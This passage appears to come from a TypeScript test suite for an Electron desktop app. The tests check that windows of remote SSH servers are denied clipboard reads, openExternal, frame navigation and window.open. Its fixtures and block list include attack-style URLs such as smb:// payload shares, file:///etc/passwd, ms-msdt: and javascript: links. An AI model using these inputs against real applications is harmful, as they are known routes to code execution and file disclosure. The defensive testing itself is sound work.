                expect(effects.permissionRequestHandler).to.be.a('function');
                expect(effects.permissionCheckHandler).to.be.a('function');
            });

            it('refuses the window of an SSH server everything except full screen and writing the sanitized clipboard', async () => {
                for (const permission of ['clipboard-read', 'deprecated-sync-clipboard-read', 'media', 'geolocation', 'notifications', 'openExternal', 'midi', 'midiSysex',
                    'display-capture', 'window-management', 'fileSystem', 'usb', 'hid', 'serial', 'keyboardLock', 'unknown']) {
                    expect(await ask(ssh, permission, SSH_PAGE), `request ${permission}`).to.equal(false);
                    expect(check(ssh, permission, `http://localhost:${TUNNEL_PORT}`), `check ${permission}`).to.equal(false);
                }
                for (const permission of ['fullscreen', 'clipboard-sanitized-write']) {
                    expect(await ask(ssh, permission, SSH_PAGE), `request ${permission}`).to.equal(true);
                    expect(check(ssh, permission, `http://localhost:${TUNNEL_PORT}`), `check ${permission}`).to.equal(true);
                }
            });

            it('refuses what a frame of the window of an SSH server asks, whatever its scheme: an iframe of file: or a custom scheme cannot reach openExternal', async () => {
                for (const frame of ['file:///etc/hosts', 'smb://evil.example/share', 'x-evil://payload', 'about:blank', 'null', '']) {
                    expect(await ask(ssh, 'openExternal', frame), `request from "${frame}"`).to.equal(false);
                    expect(check(ssh, 'openExternal', frame), `check from "${frame}"`).to.equal(false);
                }
            });

            it('keeps granting the desktop\'s own window what it had: dictation, notifications, reading and writing the clipboard', async () => {
                for (const permission of ['media', 'notifications', 'clipboard-read', 'deprecated-sync-clipboard-read', 'geolocation', 'fullscreen', 'clipboard-sanitized-write']) {
                    expect(await ask(local, permission, LOCAL_PAGE), `request ${permission}`).to.equal(true);
                    expect(await ask(local, permission), `request ${permission} without a frame url`).to.equal(true);
                    expect(check(local, permission, `http://localhost:${LOCAL_PORT}`), `check ${permission}`).to.equal(true);
                    expect(check(local, permission, 'file:///'), `check ${permission} for a file:// page`).to.equal(true);
                }
            });

            it('treats a frame of the desktop\'s own window that is not a local page like the window of an SSH server', async () => {
                expect(await ask(local, 'media', 'https://evil.example/')).to.equal(false);
                expect(await ask(local, 'clipboard-read', `http://localhost:${TUNNEL_PORT}/`)).to.equal(false);
                expect(await ask(local, 'fullscreen', 'https://evil.example/')).to.equal(true);
            });

            it('leaves alone the web contents that are no window of the app (the views of the embedded Browser)', async () => {
                expect(await ask(view, 'geolocation', 'https://preview.example/')).to.equal(true);
                expect(check(view, 'notifications', 'https://preview.example')).to.equal(true);
            });

            it('has no window for a worker: only a local origin counts, and an unknown one does not', () => {
                expect(check(null, 'notifications', `http://localhost:${LOCAL_PORT}`)).to.equal(true);
                expect(check(null, 'notifications', `http://localhost:${TUNNEL_PORT}`)).to.equal(false);
                expect(check(null, 'notifications', 'https://evil.example')).to.equal(false);
                expect(check(null, 'notifications', '')).to.equal(false);
                expect(check(null, 'fullscreen', 'https://evil.example')).to.equal(true);
            });

            it('refuses when it cannot tell what asked (the window lookup fails, or a handler throws)', async () => {
                const original = FakeBrowserWindow.fromWebContents;
                (FakeBrowserWindow as any).fromWebContents = () => { throw new Error('no windows'); };
                try {
                    expect(await ask(ssh, 'clipboard-read', SSH_PAGE)).to.equal(false);
                    expect(await ask(view, 'clipboard-read', 'https://preview.example/')).to.equal(false);
                } finally {
                    (FakeBrowserWindow as any).fromWebContents = original;
                }
                const throwing = { get mainFrame(): never { throw new Error('destroyed'); }, getURL: () => { throw new Error('destroyed'); }, id: 2 };
                new FakeBrowserWindow({}, throwing as any);
                expect(await ask(throwing, 'clipboard-read', SSH_PAGE)).to.equal(false);
            });
        });

        describe('navigation of frames', () => {

            beforeEach(() => {
                for (const webContents of [local, ssh, view]) {
                    contents.configure(webContents as any, () => undefined);
                }
            });

            /** `true` when the navigation was prevented. */
            function navigate(webContents: FakeWebContents, url: string, isMainFrame: boolean, eventName = 'will-frame-navigate'): boolean {
                let prevented = false;
                webContents.emit(eventName, { url, isMainFrame, preventDefault: () => { prevented = true; } });
                return prevented;
            }

            const BLOCKED = ['smb://evil.example/share', 'file:///etc/passwd', 'file:///Applications/Calculator.app', 'x-evil-scheme://payload', 'vscode://x', 'ms-msdt:/id',
                'data:text/html,<script>1</script>', 'ftp://evil.example/', 'not a url', ''];

            it('stops the window of an SSH server from taking any frame, subframes and the main frame, to smb:, file:, a custom scheme or data:', () => {
                for (const url of BLOCKED) {
                    expect(navigate(ssh, url, false), `subframe -> ${url}`).to.equal(true);
                    expect(navigate(ssh, url, true), `main frame -> ${url}`).to.equal(true);
                    expect(navigate(ssh, url, false, 'will-redirect'), `redirect -> ${url}`).to.equal(true);
                }
            });

            it('lets the window of an SSH server keep http(s): its own origin and the previews and webviews it serves', () => {
                for (const url of [`http://localhost:${TUNNEL_PORT}/?port=${TUNNEL_PORT}#/home`, `http://localhost:${TUNNEL_PORT}/webview/x`, 'https://example.com/docs']) {
                    expect(navigate(ssh, url, false), `subframe -> ${url}`).to.equal(false);
                    expect(navigate(ssh, url, true), `main frame -> ${url}`).to.equal(false);
                    expect(navigate(ssh, url, false, 'will-redirect'), `redirect -> ${url}`).to.equal(false);
                }
            });

            it('lets a subframe of the window of an SSH server hold its own documents (about:blank, about:srcdoc, blob:), never the main frame, and no other about:', () => {
                for (const url of ['about:blank', 'about:srcdoc', `blob:http://localhost:${TUNNEL_PORT}/6f9c`]) {
                    expect(navigate(ssh, url, false), `subframe -> ${url}`).to.equal(false);
                    expect(navigate(ssh, url, true), `main frame -> ${url}`).to.equal(true);
                }
                expect(navigate(ssh, 'about:config', false)).to.equal(true);
            });

            it('leaves the desktop\'s own window and the views that are no window as they were', () => {
                for (const webContents of [local, view]) {
                    for (const url of BLOCKED) {
                        expect(navigate(webContents, url, false), `${webContents.id}: subframe -> ${url}`).to.equal(false);
                        expect(navigate(webContents, url, true), `${webContents.id}: main frame -> ${url}`).to.equal(false);
                    }
                }
            });

            it('decides from the page the window shows now: a window that was the desktop\'s and turned into a remote page is confined', () => {
                local.url = SSH_PAGE;
                expect(navigate(local, 'smb://evil.example/share', false)).to.equal(true);
                local.url = LOCAL_PAGE;
                expect(navigate(local, 'smb://evil.example/share', false)).to.equal(false);
            });
        });

        describe('window.open and links', () => {

            /** Upstream's `ElectronMainApplication` with nothing injected but what its `onWebContentsCreated` reads (its real code runs). */
            function bareUpstreamApplication(): any {
                return Object.assign(Object.create(upstreamModule.ElectronMainApplication.prototype), {
                    globals: { THEIA_SECONDARY_WINDOW_HTML_PATH: '/app/lib/frontend/secondary-window.html' },
                    useNativeWindowFrame: true,
                    // A class field of upstream, which `Object.create` does not run: the secondary window's frame is read from it.
                    didUseNativeWindowFrameOnStart: new Map<number, boolean>(),
                    // The config `start` sets (its getter throws until then); the secondary window reads its icon from it.
                    _config: { electron: {} },
                    getDefaultOptions: () => ({ minWidth: 200, minHeight: 120, webPreferences: { enableDeprecatedPaste: true } }),
                    getDefaultTheiaSecondaryWindowBounds: () => ({ width: 800, height: 600 })
                });
            }

            /** What `QaapElectronMainApplication.onWebContentsCreated` does: upstream's real handlers, with the rules around them. */
            function configureWithUpstream(webContents: FakeWebContents): void {
                const upstreamApplication = bareUpstreamApplication();
                contents.configure(webContents as any, () => upstreamApplication.onWebContentsCreated({}, webContents));
            }

            const open = (webContents: FakeWebContents, url: string): any =>
                webContents.windowOpenHandler!({ url, frameName: '', features: '', disposition: 'foreground-tab', referrer: {} });

            it('control: upstream alone opens the system browser for window.open of an https page with no question, and offers any scheme in a generic dialog', async () => {
                bareUpstreamApplication().onWebContentsCreated({}, ssh);
                expect(open(ssh, 'https://example.com/docs')).to.deep.equal({ action: 'deny' });
                effects.dialogAnswer = 0;
                open(ssh, 'smb://evil.example/share/Payload.app');
                expect(effects.openExternal).to.deep.equal(['https://example.com/docs', 'smb://evil.example/share/Payload.app']);
                expect(effects.dialogs).to.have.length(0);
                expect(effects.syncDialogs).to.have.length(1);
            });

            it('denies every window.open of a window of an SSH server and hands an http(s) address to the native confirmation, which defaults to Cancel', async () => {
                configureWithUpstream(ssh);
                effects.dialogAnswer = 1;
                expect(open(ssh, 'https://example.com/docs')).to.deep.equal({ action: 'deny' });
                await tick();
                expect(effects.dialogs).to.have.length(1);
                expect(effects.dialogs[0].detail).to.equal('https://example.com/docs');
                expect(effects.dialogs[0].defaultId).to.equal(1);
                expect(effects.openExternal).to.deep.equal([]);
                expect(effects.syncDialogs).to.have.length(0);
            });

            it('opens the link in the system browser only after the user confirmed it', async () => {
                configureWithUpstream(ssh);
                effects.dialogAnswer = 0;
                expect(open(ssh, 'http://example.com/a?b=c')).to.deep.equal({ action: 'deny' });
                await tick();
                expect(effects.openExternal).to.deep.equal(['http://example.com/a?b=c']);
                expect(effects.syncDialogs).to.have.length(0);
            });

            it('drops every other scheme, and an address with credentials, without a dialog and without opening anything', async () => {
                configureWithUpstream(ssh);
                effects.dialogAnswer = 0;
                for (const url of ['smb://evil.example/share/Payload.app', 'file:///System/Applications/Calculator.app', 'vscode://x', 'x-apple.systempreferences:',
                    'ssh://evil.example', 'javascript:alert(1)', 'data:text/html,x', 'https://user:password@evil.example/',
                    'https://example.com/' + 'a'.repeat(3000), 'not a url', '']) {
                    expect(open(ssh, url), url.slice(0, 40)).to.deep.equal({ action: 'deny' });
                }
                await tick();
                expect(effects.dialogs).to.have.length(0);
                expect(effects.syncDialogs).to.have.length(0);
                expect(effects.openExternal).to.deep.equal([]);
            });

            it('opens no secondary window for a window of an SSH server', () => {
                configureWithUpstream(ssh);
                expect(open(ssh, 'file:///app/lib/frontend/secondary-window.html')).to.deep.equal({ action: 'deny' });
            });

            it('runs upstream\'s handler unchanged for the desktop\'s own window: https opens with no dialog, other schemes ask, secondary windows open', async () => {
                configureWithUpstream(local);
                expect(open(local, 'https://example.com/docs')).to.deep.equal({ action: 'deny' });
                expect(effects.openExternal).to.deep.equal(['https://example.com/docs']);
                expect(effects.dialogs).to.have.length(0);
                expect(effects.syncDialogs).to.have.length(0);

                effects.dialogAnswer = 1;
                open(local, 'smb://share/x');
                expect(effects.syncDialogs).to.have.length(1);
                expect(effects.openExternal).to.have.length(1);
                effects.dialogAnswer = 0;
                open(local, 'smb://share/x');
                expect(effects.openExternal).to.deep.equal(['https://example.com/docs', 'smb://share/x']);

                const secondary = open(local, 'file:///app/lib/frontend/secondary-window.html');
                expect(secondary.action).to.equal('allow');
                expect(secondary.overrideBrowserWindowOptions.frame).to.equal(true);
                await tick();
                expect(effects.dialogs).to.have.length(0);
            });

            it('runs upstream\'s handler for web contents that are no window, and refuses everything when upstream registered none', () => {
                configureWithUpstream(view);
                expect(open(view, 'https://example.com/docs')).to.deep.equal({ action: 'deny' });
                expect(effects.openExternal).to.deep.equal(['https://example.com/docs']);

                const bare = new FakeWebContents(7, LOCAL_PAGE);
                new FakeBrowserWindow({}, bare);
                contents.configure(bare as any, () => undefined);
                expect(open(bare, 'https://example.com/docs')).to.deep.equal({ action: 'deny' });
                expect(effects.openExternal).to.have.length(1);
            });

            it('puts the window open handler back as it found it, also when upstream\'s registration throws, and still hooks the navigation', () => {
                const failing = new FakeWebContents(8, SSH_PAGE);
                expect(() => contents.configure(failing as any, () => { throw new Error('upstream failed'); })).to.throw('upstream failed');
                expect(Object.prototype.hasOwnProperty.call(failing, 'setWindowOpenHandler')).to.equal(false);
                // The window of an SSH server got its own handler, and the registration that was captured never became the one that is set.
                const registered = new FakeWebContents(9, SSH_PAGE);
                new FakeBrowserWindow({}, registered);
                contents.configure(registered as any, () => registered.setWindowOpenHandler(() => ({ action: 'allow' })));
                expect(Object.prototype.hasOwnProperty.call(registered, 'setWindowOpenHandler')).to.equal(false);
                expect(open(registered, 'https://example.com/')).to.deep.equal({ action: 'deny' });
                expect(registered.listenerCount('will-frame-navigate')).to.equal(1);
            });
        });
    });
});
